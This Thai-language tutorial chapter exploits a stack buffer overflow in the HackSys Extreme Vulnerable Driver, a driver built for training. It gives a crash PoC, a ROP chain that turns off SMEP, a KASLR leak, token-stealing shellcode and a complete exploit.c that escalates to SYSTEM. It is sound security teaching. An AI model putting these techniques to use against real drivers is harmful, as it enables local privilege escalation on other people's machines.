---
title: "HEVD: Stack Buffer Overflow"
order: 10
draft: false
description: Stack Buffer Overflow ตัวแรกใน Ring 0 กับ HackSys Extreme Vulnerable Driver ตั้งแต่จอฟ้าไปจนถึง SYSTEM
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/cover.png
downloads:
  - name: win-hevd-stack-overflow.zip
    url: /downloads/pwnbook/windows/win-hevd-stack-overflow.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> `Driver` ที่ใช้ในบทนี้ และ บทต่อ ๆ ไปของฝั่ง `Windows Kernel` คือ [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ที่จัดทำโดย [HackSys Team](https://hacksys.io/) ครับ เป็น `Driver` ที่ตั้งใจเขียนให้มีช่องโหว่ครบทุกแบบเพื่อให้คนได้ฝึกกัน ผมขอยก credit ฝั่งโจทย์ทั้งหมดให้เค้าครับ

# บทนำ

จาก [บทที่แล้ว](/pwnbook/windows/kernel-fundamental/introduction-to-windows-kernel-exploitation/) เรารู้แล้วว่าเป้าหมายของเราคือ copy `Token` ของ `System` มาใส่ Process ตัวเอง และ เราทำมันด้วย debugger ไปแล้ว

บทนี้เราจะทำแบบเดียวกัน แต่ **ไม่มี debugger ช่วย** มีแค่บัคใน `Driver` ครับ และ บัคแรกที่เราจะเล่นก็คือเพื่อนเก่าของเรา `Stack Buffer Overflow` นั่นเอง

สิ่งที่ต้องทำมี 4 ขั้น

1. เขียนทับ `Return Address` ใน `Ring 0`
2. bypass `SMEP` ด้วย `ROP`
3. รัน shellcode ที่ทำ `Token Stealing`
4. **กลับออกมาจาก `Kernel` แบบไม่จอฟ้า**

ข้อ 4 นี่แหละครับที่ฝั่ง User ไม่เคยต้องสนใจ 555

----
# เตรียม Lab

โหลด `HEVD.3.00.zip` จากหน้า [Releases](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/releases) แล้วเอา `HEVD.sys` กับ `HEVD.pdb` จาก folder `driver\vulnerable\x64` มาวางไว้ที่ `C:\pwn\hevd` ครับ

```bash title="cmd (Administrator)"
bcdedit /set testsigning on
sc create HEVD type= kernel start= demand binPath= C:\pwn\hevd\HEVD.sys
shutdown /r /t 0
```

```bash title="หลัง restart (ต้องสั่งใหม่ทุกครั้งที่เปิดเครื่อง)"
sc start HEVD
```

- `testsigning on` คือการปิด `DSE` บางส่วน ให้ Windows ยอมโหลด `Driver` ที่ sign ด้วย certificate ที่ไม่ได้มาจาก Microsoft (`HEVD.sys` sign มาด้วย certificate ของ HackSys Team เอง)
- `sc create` ลงทะเบียน `Driver` เป็น service ส่วน `sc start` คือโหลดมันเข้า `Kernel`

> [!WARNING]
> ทำใน VM เท่านั้นนะครับ บทนี้เราจะทำเครื่องจอฟ้ากันหลายรอบ

> [!NOTE] ปิด KVA Shadow
> เครื่องที่ CPU โดน `Meltdown` Windows จะเปิด `KVA Shadow` ไว้ ซึ่งมีผลข้างเคียงคือ page ของ User ทั้งหมดจะรันไม่ได้เลยเมื่ออยู่ใน `Ring 0` ต่อให้ปิด `SMEP` แล้วก็ตาม ในบทนี้ผมปิดมันไว้ก่อนเพื่อให้เราโฟกัสที่ `SMEP` อย่างเดียวครับ
> ```bash
> reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v FeatureSettingsOverride /t REG_DWORD /d 3 /f
> reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v FeatureSettingsOverrideMask /t REG_DWORD /d 3 /f
> ```
> เช็คได้จาก `rdmsr c0000082` ถ้าได้ `nt!KiSystemCall64` (ไม่มี `Shadow`) คือปิดแล้ว

# ช่องโหว่

`HEVD` มี source code ให้อ่านครับ ตัวที่เราสนใจอยู่ในไฟล์ [BufferOverflowStack.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/BufferOverflowStack.c)

```c title="BufferOverflowStack.c (ตัดมาบางส่วน)" {1,8,14,22}
__declspec(safebuffers)                                         // [1]
NTSTATUS
TriggerBufferOverflowStack(
    _In_ PVOID UserBuffer,
    _In_ SIZE_T Size
)
{
    ULONG KernelBuffer[BUFFER_SIZE] = { 0 };                    // [2] 512 * 4 = 0x800 bytes

    __try
    {
        ProbeForRead(UserBuffer, sizeof(KernelBuffer), (ULONG)__alignof(UCHAR));

        RtlCopyMemory((PVOID)KernelBuffer, UserBuffer, Size);   // [3] Size มาจากเรา
    }
    ...
}

NTSTATUS BufferOverflowStackIoctlHandler(_In_ PIRP Irp, _In_ PIO_STACK_LOCATION IrpSp)
{
    UserBuffer = IrpSp->Parameters.DeviceIoControl.Type3InputBuffer;
    Size = IrpSp->Parameters.DeviceIoControl.InputBufferLength;  // [4]
    ...
    Status = TriggerBufferOverflowStack(UserBuffer, Size);
}
```

- `[2]` buffer บน stack ขนาด `0x800` bytes
- `[3]` `RtlCopyMemory` (= `memcpy`) copy ข้อมูลจาก User มา `Size` bytes
- `[4]` `Size` คือ `InputBufferLength` ซึ่งก็คือ argument `nInBufferSize` ที่เราใส่ตอนเรียก `DeviceIoControl` **เราคุมได้เต็ม ๆ**
- `[1]` `__declspec(safebuffers)` คือบอก compiler ว่า **ไม่ต้องใส่ `/GS` cookie** ให้ function นี้ (version ที่มี cookie จะอยู่อีกโจทย์นึง)

`Stack Buffer Overflow` แบบเดียวกับ [บทแรกของฝั่ง User](/pwnbook/windows/stack-based/stack-buffer-overflow/) เป๊ะเลยครับ

วิธีเรียกมันจากฝั่ง User

| | ค่า |
|:---|:---|
| ชื่อ device | `\\.\HackSysExtremeVulnerableDriver` |
| `IOCTL` code | `0x222003` |

# Stack Layout

เปิด `WinDbg` แบบ `Local Kernel Debugging` (`windbg -kl`) แล้วดูท้าย function กันครับ

```text title="WinDbg"
lkd> .sympath+ C:\pwn\hevd
lkd> .reload
```

![windbg](/images/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/hevd-windbg.png "ท้าย function TriggerBufferOverflowStack และ gadget 2 ตัวที่เราจะใช้ทีหลัง")

เอามารวมกับต้น function (`sub rsp, 820h` และ buffer อยู่ที่ `rsp+20h`) จะได้ stack หน้าตาแบบนี้

```stack title="Stack ของ TriggerBufferOverflowStack"
rsp+0x020 | KernelBuffer (0x800 bytes) | ← memcpy เริ่มเขียนตรงนี้
...
rsp+0x820 | saved r15 | buffer + 0x800
rsp+0x828 | saved r14 | buffer + 0x808
rsp+0x830 | saved r12 | buffer + 0x810
! rsp+0x838 | Return Address | buffer + 0x818
--- stack ของ BufferOverflowStackIoctlHandler
* rsp+0x840 | saved rbx | `[r11+20h]`
* rsp+0x848 | saved rsi | `[r11+28h]`
* rsp+0x850 | saved rdi | `[r11+30h]`
rsp+0x858 | (ว่าง) |
+ rsp+0x868 | Return Address ของ IoctlHandler | กลับไป `IrpDeviceIoCtlHandler`
```

**offset ไปถึง `Return Address` = `0x818`** ครับ

แล้วสังเกตอีกอย่างนึง ตอนจบ function มัน restore register กลับมาทั้งหมด 6 ตัว (`rbx`, `rsi`, `rdi`, `r12`, `r14`, `r15`) ซึ่งทุกตัวอยู่ในระยะที่เราเขียนทับ เพราะฉะนั้นแล้วตอนที่เราคุม `RIP` ได้ register 6 ตัวนี้จะเป็นขยะหมด จำไว้ก่อนนะครับ เดี๋ยวมันจะกลับมาหลอกหลอนเราในขั้นสุดท้าย

# ขั้นที่ 1: จอฟ้า

เริ่มจากทำให้พังก่อนเลยครับ ถม `0x818` bytes แล้วตามด้วย `Return Address` มั่ว ๆ

```c title="crash.c"
// crash.c : เขียนทับ Return Address ของ TriggerBufferOverflowStack
#include <stdio.h>
#include <string.h>
#include <windows.h>

#define IOCTL_STACK_OVERFLOW 0x222003

int main(void) {
    char  buf[0x818 + 8];
    DWORD ret;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("open failed"); return 1; }

    memset(buf, 'A', 0x818);                        // buffer + r15, r14, r12
    memset(buf + 0x818, 'B', 8);                    // Return Address

    puts("bye bye~");
    DeviceIoControl(h, IOCTL_STACK_OVERFLOW, buf, sizeof(buf), NULL, 0, &ret, NULL);
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl crash.c
crash.exe
```

![bsod](/images/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/bsod.png "จอฟ้าของจริง")

ยินดีด้วยครับ จอฟ้าแรกของเรา 🎉

`Stop code` ที่ได้คือ `UNEXPECTED_KERNEL_MODE_TRAP` (`0x7F`) ครับ CPU `ret` ไปที่ `0x4242424242424242` ซึ่งไม่ใช่ address ที่ใช้ได้ แล้ว `Kernel` พยายามจัดการ exception บน stack ที่เราทำพังไปแล้ว เลย fault ซ้อน fault จนไปต่อไม่ได้

ฝั่ง User โปรแกรมพังก็แค่โปรแกรมเดียว แต่นี่คือ **ทั้งเครื่อง** ทุกโปรแกรมที่เปิดอยู่หายหมด เครื่อง restart เอง แล้วเหลือไว้ให้แค่ไฟล์ dump ใน `C:\Windows\Minidump`

> [!TIP]
> ไฟล์ dump เปิดดูด้วย `WinDbg` ได้ครับ (`File` > `Open Crash Dump`) แล้วสั่ง `!analyze -v` มันจะบอกว่าพังเพราะอะไร พังที่ไหน register ตอนนั้นเป็นยังไง ในเมื่อเราตั้ง breakpoint ไม่ได้ ไฟล์ dump นี่แหละครับคือ debugger ของเรา

# ขั้นที่ 2: SMEP

ถ้าเป็นฝั่ง User ที่ปิด `DEP` เราก็แค่ชี้ `Return Address` ไปที่ shellcode ใช่ไหมครับ ใน `Kernel` ก็ทำได้เหมือนกัน และ ง่ายกว่าด้วย เพราะเราวาง shellcode ไว้ใน memory ของโปรแกรมเราเองได้เลย (`VirtualAlloc` แบบ `RWX`) address ก็รู้อยู่แล้ว ท่านี้เรียกว่า `ret2usr`

ผมลองแล้วครับ ผลคือ

```text title="WinDbg (ไฟล์ dump)"
0: kd> .bugcheck
Bugcheck code 000000FC
Arguments 00000204`6d1a0000 00000000`1901f867 fffff38c`99596f30 00000000`80000005

0: kd> k
Child-SP          RetAddr           Call Site
fffff38c`99596c58 fffff807`722d6cc7 nt!KeBugCheckEx
fffff38c`99596c60 fffff807`7228d3ff nt!MiCheckSystemNxFault+0x160f13
...
fffff38c`99596f30 00000204`6d1a0000 nt!KiPageFault+0x356
```

จอฟ้าอีกรอบ รหัส `0xFC` = `ATTEMPTED_EXECUTE_OF_NOEXECUTE_MEMORY` และ argument แรก `000002046d1a0000` ก็คือ address ของ shellcode เราเอง

ข่าวดีคือ **เราคุม `RIP` ใน `Ring 0` ได้แล้ว** CPU กระโดดไปที่ shellcode ของเราจริง ๆ \
ข่าวร้ายคือมันไม่ยอมรัน และ คนที่ขวางอยู่ก็คือ **`SMEP`** ครับ

> [!IMPORTANT] SMEP (Supervisor Mode Execution Prevention)
> ถ้า CPU อยู่ใน `Ring 0` แล้วพยายามรัน code ที่อยู่ใน page ของ User มันจะ fault ทันที \
> `SMEP` เปิด/ปิดด้วย **bit ที่ 20 ของ register `CR4`**

## ROP ปิด SMEP

`CR4` เป็น register ธรรมดาครับ code ใน `Ring 0` เขียนมันได้ และ ตอนนี้เราคุม `RIP` ใน `Ring 0` อยู่ เพราะฉะนั้นแล้วเราก็ใช้ `ROP` (ด้วย gadget ของ `Kernel` เอง ซึ่ง `SMEP` ไม่ได้ห้าม) ปิด bit นั้นก่อน แล้วค่อยกระโดดไป shellcode

ต้องการ gadget แค่ 2 ตัว หาได้จาก `C:\Windows\System32\ntoskrnl.exe` ด้วย `ROPgadget` / `rp++` เหมือนที่ทำในบท [ROP](/pwnbook/windows/stack-based/rop/)

| Gadget | offset จาก `nt` |
|:---|:---|
| `pop rcx ; ret` | `0x21e64d` |
| `mov cr4, rcx ; ret` | `0x3b0c37` |

ส่วนค่า `CR4` ปัจจุบันดูได้จากไฟล์ dump เมื่อกี้เลยครับ

```text title="WinDbg (ไฟล์ dump)"
0: kd> r cr4
cr4=00000000003506f8
```

```text
0x3506f8 = 0011 0101 0000 0110 1111 1000
              ^ bit 20 (SMEP)
0x2506f8 = ค่าเดิมที่ปิด bit 20
```

## KASLR

gadget เป็น offset จาก base ของ `nt` ซึ่งโดนสุ่มทุกครั้งที่ boot (`KASLR`) แต่ฝั่ง Windows มี API ที่บอก base ของ `Driver` ทุกตัวให้เราตรง ๆ เลยครับ

```c
LPVOID drivers[1024];
EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
// drivers[0] = base ของ ntoskrnl.exe
```

> [!NOTE]
> ท่านี้ใช้ได้กับ Process ที่เป็น `Medium Integrity` ขึ้นไป (โปรแกรมปกติที่เราเปิดเอง) ถ้าอยู่ใน sandbox (`Low Integrity`) จะได้ `0` กลับมา และ Windows 11 24H2 เป็นต้นไปก็ปิดช่องนี้สำหรับ Process ที่ไม่มี `SeDebugPrivilege` แล้ว ตอนนั้นต้องหา leak จากบัคจริง ๆ แบบที่ทำในฝั่ง User

# ขั้นที่ 3: Shellcode

shellcode ของเราทำสิ่งเดียวกับที่ทำด้วยมือใน `WinDbg` บทที่แล้วเลยครับ

```flow title="Token Stealing shellcode"
gs:[0x188] | _KTHREAD ของ thread ปัจจุบัน | `gs` ใน Ring 0 ชี้ไปที่ `_KPCR`
+0xb8 | _EPROCESS ของ Process เรา | `ApcState.Process`
* +0x448 | ไล่ ActiveProcessLinks | วนไปจนเจอ `UniqueProcessId` (`+0x440`) = 4
! +0x4b8 | อ่าน Token ของ System |
+ +0x4b8 | เขียนลง _EPROCESS ของเรา |
```

```nasm title="shellcode.s (ครึ่งแรก)"
    mov rax, gs:[0x188]             ; _KTHREAD
    mov rax, [rax+0xb8]             ; _EPROCESS ของเรา
    mov r8, rax
find:
    mov rax, [rax+0x448]            ; ActiveProcessLinks.Flink
    sub rax, 0x448                  ; กลับไปที่ต้น _EPROCESS
    cmp qword ptr [rax+0x440], 4    ; PID 4 (System) ?
    jne find
    mov rcx, [rax+0x4b8]            ; Token ของ System
    and cl, 0xf0                    ; ล้าง 4 bits ล่าง (ตัวนับ reference)
    mov [r8+0x4b8], rcx             ; ใส่ให้ Process เรา
```

> [!WARNING]
> offset ทั้งหมด (`0x188`, `0xb8`, `0x440`, `0x448`, `0x4b8`) เป็นของ Windows Server 2022 build 20348 ครับ version อื่นต้องเช็คด้วย `dt nt!_KTHREAD`, `dt nt!_EPROCESS` ใหม่

# ขั้นที่ 4: กลับบ้านให้ปลอดภัย

ถ้า shellcode จบแค่นั้น เราจะได้ `Token` ของ `SYSTEM` มาประมาณ 0.001 วินาทีแล้วจอฟ้าครับ 555 เพราะหลัง shellcode ทำงานเสร็จ `Kernel` ต้องทำงานต่อได้เหมือนไม่มีอะไรเกิดขึ้น

> 🤔 "แล้วเราพังอะไรไปบ้าง ?"

| สิ่งที่พัง | แก้ยังไง |
|:---|:---|
| `r12`, `r15` (โดน `pop` ค่าขยะของเรา) | function ที่เรียก `Driver` (`nt!IopSynchronousServiceTail`) ยังใช้ 2 ตัวนี้ต่อ และ ในกรณีของเราค่าที่ถูกคือ `0` ทั้งคู่ |
| `r14` | ไม่ต้องทำอะไร `IrpDeviceIoCtlHandler` `pop r14` คืนเองจาก stack ของมัน |
| `rbx`, `rdi` | `IrpDeviceIoCtlHandler` ใช้เป็น argument ของ `DbgPrintEx` แล้ว restore เองทีหลัง ใส่ค่าเดิม (`3`, `0x4d`) ให้เรียบร้อย |
| `rsi` | ไม่ต้องทำอะไร โดนเขียนทับด้วย `eax` ทันที |
| `rax` | ต้องเป็น `0` (`STATUS_SUCCESS`) เพราะมันคือค่าที่ `Driver` return |
| `rsp` | `ROP` chain ของเรากิน stack ไป 4 ช่อง ต้องขยับอีก `0x10` ให้ไปตรงกับ `Return Address` ของ `IoctlHandler` ที่ยังอยู่ดี |
| `CR4` | เปิด `SMEP` คืน |

```memory
id: hevd-return
title: Stack ตอน TriggerBufferOverflowStack กำลังจะ ret
caption: ถ้าไม่มีใครมายุ่ง `ret` จะกลับไป `BufferOverflowStackIoctlHandler` แล้วค่อยกลับไป `IrpDeviceIoCtlHandler`
[Stack]
rsp+0x838 | กลับไป IoctlHandler | Return Address <- rsp
rsp+0x840 | saved rbx
rsp+0x848 | saved rsi
rsp+0x850 | saved rdi
rsp+0x858 | (ว่าง)
rsp+0x860 | (ว่าง)
rsp+0x868 | กลับไป IrpDeviceIoCtlHandler | Return Address ของ IoctlHandler #green
--- overflow ของเราทับไป 4 ช่อง ส่วน 3 ช่องล่างไม่ได้แตะ
rsp+0x838 = pop rcx ; ret | gadget #red
rsp+0x840 = 0x2506f8 | CR4 ที่ปิด SMEP #gold
rsp+0x848 = mov cr4, rcx ; ret | gadget #red
rsp+0x850 = address ของ shellcode | User space #red
--- `ROP` chain ทำงานจนจบ `SMEP` ปิดแล้ว และ `ret` ตัวสุดท้ายกระโดดเข้า shellcode
rsp+0x838 .. rsp+0x850 #dim
rsp -> rsp+0x858
--- shellcode ทำ `add rsp, 0x10` เพื่อข้าม 2 ช่องที่ว่าง
rsp -> rsp+0x868
--- `ret` สุดท้ายหยิบ `Return Address` ที่ยังอยู่ดี กลับเข้า `IrpDeviceIoCtlHandler` เหมือนไม่มีอะไรเกิดขึ้น
rsp+0x868 #gold
```

เราจะข้าม `BufferOverflowStackIoctlHandler` ไปเลยครับ (มันเหลือแค่ `add rsp, 28h ; ret` ไม่ได้ทำอะไรแล้ว) แล้ว return ตรงไปที่ `IrpDeviceIoCtlHandler` เอง

ส่วนเรื่องเปิด `SMEP` คืนมีปัญหานิดนึง ถ้า shellcode สั่ง `mov cr4` เอง instruction ถัดไปของ shellcode จะรันไม่ได้ทันที (เพราะ `SMEP` กลับมาแล้ว แต่เรายังอยู่ใน page ของ User) เพราะฉะนั้นแล้วเราจะ **กระโดดไปใช้ gadget `mov cr4, rcx ; ret` ตัวเดิมเป็นคำสั่งสุดท้าย** ครับ มันอยู่ใน `Kernel` เปิด `SMEP` เสร็จแล้ว `ret` ต่อให้เราเลย

```nasm title="shellcode.s (ครึ่งหลัง)"
    xor r12, r12
    xor r15, r15
    mov ebx, 3
    mov edi, 0x4d
    xor eax, eax                    ; STATUS_SUCCESS
    add rsp, 0x10                   ; rsp -> Return Address ของ IoctlHandler
    movabs rcx, 0x3506f8            ; CR4 เดิม
    movabs rdx, <mov cr4, rcx ; ret>
    jmp rdx                         ; เปิด SMEP แล้ว ret กลับเข้า IrpDeviceIoCtlHandler
```

> [!TIP]
> ส่วนนี้คือส่วนที่ **ต่างกันไปตามบัค และ ตาม version ของ `Driver`** ครับ ไม่มีสูตรสำเร็จ ต้องอ่าน assembly ของ function ที่อยู่เหนือเราขึ้นไปแล้วดูว่ามันคาดหวังอะไรบ้าง ถ้าทำผิดก็จอฟ้า แล้วเปิดไฟล์ dump มาดูว่าพังตรงไหน วนไปจนกว่าจะรอด

# Exploit

```c title="exploit.c"
// exploit.c : HEVD Stack Buffer Overflow (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_STACK_OVERFLOW 0x222003

#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8          // 0x3506f8 ที่ปิด bit 20 (SMEP)
#define CR4_ORIGINAL  0x3506f8

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x4d, 0x31, 0xe4,                                       // xor r12, r12             ; --- เก็บกวาด ---
    0x4d, 0x31, 0xff,                                       // xor r15, r15
    0xbb, 0x03, 0x00, 0x00, 0x00,                           // mov ebx, 3
    0xbf, 0x4d, 0x00, 0x00, 0x00,                           // mov edi, 0x4d
    0x31, 0xc0,                                             // xor eax, eax             ; STATUS_SUCCESS
    0x48, 0x83, 0xc4, 0x10,                                 // add rsp, 0x10
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

int main(int argc, char **argv) {
    LPVOID drivers[1024];
    DWORD  needed, ret;
    char   buf[0x818 + 0x20];
    unsigned long long *rop = (unsigned long long *)(buf + 0x818);

    // [1] leak base ของ Kernel (ตัวแรกใน list คือ ntoskrnl.exe เสมอ)
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    unsigned long long nt = (unsigned long long)drivers[0];
    printf("[+] nt base   = %llx\n", nt);

    // [2] วาง shellcode ไว้ใน memory ของเราเอง
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(unsigned long long *)(shellcode + 0x53) = CR4_ORIGINAL;
    *(unsigned long long *)(shellcode + 0x5d) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));
    printf("[+] shellcode = %p\n", sc);

    // [3] payload
    memset(buf, 'A', 0x818);
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (unsigned long long)sc;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    puts("[+] sending payload");
    DeviceIoControl(h, IOCTL_STACK_OVERFLOW, buf, sizeof(buf), NULL, 0, &ret, NULL);

    // [4] ถ้ามาถึงตรงนี้ได้ แปลว่ากลับมาจาก Kernel แบบไม่พัง
    puts("[+] back in user mode");
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

```payload title="buffer ที่ส่งให้ DeviceIoControl"
mark: 0x800 = saved r15
mark: 0x818 = return address
"A" * 0x818 | buffer + `r15`, `r14`, `r12` #dim
p64(nt + 0x21e64d) | `pop rcx ; ret` ทับ Return Address #red
p64(0x2506f8) | `CR4` ที่ปิด `SMEP` #gold
p64(nt + 0x3b0c37) | `mov cr4, rcx ; ret` #red
p64(shellcode) | address ใน User space #green
```

```bash title="x64 Native Tools Command Prompt"
cl exploit.c
```

![system](/images/pwnbook/windows/kernel-stack-based/hevd-stack-buffer-overflow/exploit-system.png "จาก administrator เป็น SYSTEM")

`nt authority\system` ครับ ^^ และ ที่สำคัญคือบรรทัด `[+] back in user mode` แปลว่าเรากลับออกมาจาก `Kernel` ได้โดยไม่จอฟ้า เครื่องยังใช้งานต่อได้ปกติ ผมรันซ้ำไป 4 รอบก็ยังอยู่ดี

> [!NOTE]
> ผมรันจาก `administrator` เพราะเครื่อง lab มี user เดียวครับ แต่ exploit นี้ไม่ได้ใช้สิทธิ์ admin เลย (แค่เปิด device กับเรียก `DeviceIoControl`) user ธรรมดาก็รันได้เหมือนกัน นั่นแหละครับคือ `LPE`

# ในโลกจริง

exploit นี้ใช้ได้เพราะ lab ของเราปิดอะไรไปหลายอย่างครับ

| Mitigation | ถ้าเปิดอยู่ |
|:---|:---|
| `/GS` | function จริง ๆ จะมี cookie ต้อง leak ก่อน หรือ ใช้ท่าอื่น (โจทย์ `BufferOverflowStackGS` ของ `HEVD`) |
| `KVA Shadow` | ปิด `SMEP` อย่างเดียวไม่พอ page ของ User ยังรันไม่ได้อยู่ดี ต้องแก้ `PTE` หรือ ทำทุกอย่างด้วย `ROP` |
| `HVCI` | แก้ `CR4` / `PTE` ไม่ได้ผลแล้ว hypervisor คุมอยู่ ต้องใช้ `ROP` ล้วน หรือ ท่าที่แก้แค่ข้อมูล (data-only) |
| `KASLR` บน Windows 11 24H2+ | `EnumDeviceDrivers` ไม่บอก base แล้ว ต้องมี leak |

ไฟล์ทั้งหมดอยู่ใน `win-hevd-stack-overflow.zip` ด้านบนนะครับ (ไม่รวมตัว `Driver` โหลดได้จาก repo ของ `HEVD` โดยตรง)

ประมาณนี้ครับ!
